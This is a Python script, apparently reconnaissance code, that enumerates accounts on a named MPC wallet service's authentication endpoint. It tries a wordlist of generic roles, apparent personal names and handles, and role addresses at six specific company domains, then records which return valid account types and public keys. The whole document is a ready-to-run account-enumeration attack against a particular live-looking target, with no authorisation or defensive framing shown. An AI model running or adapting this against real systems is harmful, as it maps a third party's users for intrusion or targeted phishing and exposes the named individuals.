import requests, json, time, sys
requests.packages.urllib3.disable_warnings()
B="https://mpc.surge.dev"
S=requests.Session()
S.headers.update({"Content-Type":"application/json"})
base_words = """admin administrator root test test1 test2 test3 testing tester qa dev dev1 dev2 developer developers demo guest user user1 user2 alice bob carol dave eve frank
grace heidi ivan judy mallory oscar peggy trent victor walter wendy satoshi nakamoto vitalik
chandher chandher05 nakul nakul91 punith punithbm murugan yas yasmuru yashu harsha bnagaev hieblmi kon carson amanda
surge surgebuild surgecredit surgefinance goamby amby unspent dcn tsn enclave wallet mpc relayer signer treasury vault credit earn
lp bridge oracle indexer liquidator liquidation ops devops deployer infra infraadmin security audit auditor finance accounting support help
info contact hello team marketing growth community ambassador partnerships sales cto ceo coo engineer backend frontend fullstack intern contractor
bounty bugbounty testnet mainnet signet btc eth base usdc wallet1 wallet2 staking yield borrower lender partner api webhook notification
mail noreply no-reply alerts monitoring status admin2 admin3 administrator1 ops1 ops2 devops1 devops2 treasury1 finance1 payroll
deploy deployment ci cd build github gitlab jenkins k8s kubernetes docker infra1 monitoring1 prometheus grafana sentry
sre platform engineering products product design research labs ventures capital""".split()
domains=["surge.build","surge.dev","surge.credit","goamby.com","blocktheory.com","designstring.com"]
names=set(base_words)
for d in domains:
    for w in ["admin","devops","ops","dev","info","support","help","hello","contact","team","finance","security","chandher","nakul","punith","harsha","murugan","yas","careers","jobs","legal","compliance","marketing","engineering","founders","founder","hello","team","accounts","accounting","payroll","treasury","billing","partners","investors","press","media"]:
        names.add(f"{w}@{d}")
cands=sorted(names)
print("candidates",len(cands),flush=True)
hits={}
for i,u in enumerate(cands):
    for attempt in range(3):
        try:
            r=S.post(B+"/auth-0/get_account",params={"uuid":u},timeout=10)
            if r.status_code==200:
                j=r.json()
                if j.get("account_type") not in (None,"unknown"):
                    hits[u]=j
                    print("HIT",u,j.get("account_type"),len(j.get("public_keys",[])),flush=True)
            elif r.status_code not in (429,502,503):
                print("code",u,r.status_code,r.text[:80],flush=True)
            break
        except Exception as e:
            if attempt==2: print("ERR",u,type(e).__name__,str(e)[:60],flush=True)
            time.sleep(0.4)
    time.sleep(0.12)
json.dump(hits,open("enum_hits.json","w"),indent=1)
print("DONE hits",len(hits),flush=True)
